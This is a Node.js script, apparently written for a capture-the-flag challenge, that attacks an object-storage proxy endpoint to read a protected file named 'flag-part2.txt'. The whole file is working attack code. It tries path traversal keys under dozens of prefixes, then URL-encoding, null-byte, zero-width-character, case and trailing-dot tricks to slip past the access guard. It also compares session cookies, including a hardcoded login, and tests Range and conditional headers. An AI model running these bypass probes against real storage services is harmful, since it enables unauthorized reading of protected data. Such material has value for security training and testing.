import { req, login } from './cli.mjs';

const B = 'blog-assets-1250000000';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 40)])[1];
const short = t => (code(t) === 'AccessDenied' ? '403-DENY' : code(t));

async function rq(path, opt) {
  for (let i = 0; i < 3; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 120)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}

// ---- 1. prefix + traversal: does the guard run on raw or normalized key? ----
const prefixes = ['public', 'public/', 'assets', 'static', 'images', 'img', 'uploads', 'files', 'blog',
  'open', 'shared', 'share', 'tmp', 'temp', 'cache', 'www', 'web', 'html', 'docs', 'download', 'media',
  'res', 'resource', 'resources', 'data', 'content', 'contents', 'site', 'app', 'user', 'users', 'guest',
  'anon', 'anonymous', 'guest/', 'public-read', 'r', 'a', '1', 'v1', 'blog-assets'];
const tails = ['flag-part2.txt', '/flag-part2.txt'];
console.log('=== 1. prefix + ../flag-part2.txt (guard-on-raw vs normalized) ===');
const rows = [];
for (const p of prefixes) {
  for (const t of tails) {
    const key = `${p}/../${t.replace(/^\//, '')}`;
    const r = await rq(`/cos/${B}/${key}`);
    rows.push([key, r.status, short(r.text), r.text.length]);
  }
}
for (const [k, s, c, n] of rows) {
  const flagish = s !== 403 && s !== 404;
  console.log(` ${String(s).padEnd(4)} ${k.padEnd(46)} ${c.padEnd(12)} len=${n}${flagish ? '   <<<<<' : ''}`);
}

// ---- 2. read the object directly under each prefix (maybe a copy exists) ----
console.log('\n=== 2. direct /cos/B/<prefix>/flag-part2.txt ===');
for (const p of prefixes.slice(0, 20)) {
  const r = await rq(`/cos/${B}/${p}/flag-part2.txt`);
  if (r.status !== 404) console.log(` ${String(r.status).padEnd(4)} ${p}/flag-part2.txt  ${short(r.text)}`);
  else process.stdout.write('.');
}
console.log();

// ---- 3. case / unicode / dot tricks that may hit a different branch ----
console.log('\n=== 3. guard-branch tricks ===');
const tricks = [
  'flag-part2.txt', './flag-part2.txt', '../flag-part2.txt', '/flag-part2.txt',
  'FLAG-PART2.TXT', 'Flag-part2.Txt', 'flag-Part2.txt', 'flag-part2.TXT',
  'flag-part2.txt.', 'flag-part2.txt..', '.flag-part2.txt', '..flag-part2.txt',
  'flag-part2.txt%20', 'flag-part2.txt%09', 'flag-part2.txt%0a',
  'flag%2dpart2.txt', 'flag-part2.txt%2e', '%66lag-part2.txt',
  'flag-part2.txt\u0000', 'flag-part2.txt\u0000x',
  'flag-part2.txt\u200b', '\u200bflag-part2.txt',
  'public/../flag-part2.txt', 'public/..%2fflag-part2.txt', 'public%2f..%2fflag-part2.txt',
  './/flag-part2.txt', '././flag-part2.txt', 'a/../../flag-part2.txt',
  'flag-part2.txt/../flag-part2.txt',
  'flag-part2.txt;', 'flag-part2.txt|', 'flag-part2.txt:',
  'flag-part2.txt?sig=', 'flag-part2.txt#x',
  '%2e/flag-part2.txt', '%2e%2e/flag-part2.txt',
];
for (const k of tricks) {
  const r = await rq(`/cos/${B}/${k}`);
  console.log(` ${String(r.status).padEnd(4)} ${JSON.stringify(k).padEnd(40)} ${short(r.text).padEnd(12)} len=${r.text.length}`);
}

// ---- 4. does /cos honour a sid? compare guest vs no-cookie vs bogus on the SAME URL ----
console.log('\n=== 4. sid sensitivity on /cos ===');
const s = await login('u6677', 'Passw0rd!');
const sidv = s.sid;
for (const [label, sid] of [['no cookie', null], ['guest sid', sidv], ['bogus 32hex', 'a'.repeat(32)]]) {
  const r = await rq(`/cos/${B}/flag-part2.txt`, sid ? { sid } : {});
  console.log(` ${String(r.status).padEnd(4)} ${label.padEnd(14)} ${short(r.text)}`);
}

// ---- 5. sanity: is the object body reachable at all? try HEAD/GET with Range ----
console.log('\n=== 5. object reachability probes ===');
for (const opt of [
  ['Range bytes=0-', { headers: { Range: 'bytes=0-' }, sid: sidv }],
  ['If-Modified-Since', { headers: { 'If-Modified-Since': 'Mon, 01 Jan 1990 00:00:00 GMT' }, sid: sidv }],
  ['Accept json', { headers: { Accept: 'application/json' }, sid: sidv }],
  ['method GET explicit', { method: 'GET', sid: sidv }],
]) {
  const r = await rq(`/cos/${B}/flag-part2.txt`, opt[1]);
  console.log(` ${String(r.status).padEnd(4)} ${opt[0].padEnd(20)} ${short(r.text)} len=${r.text.length}`);
}
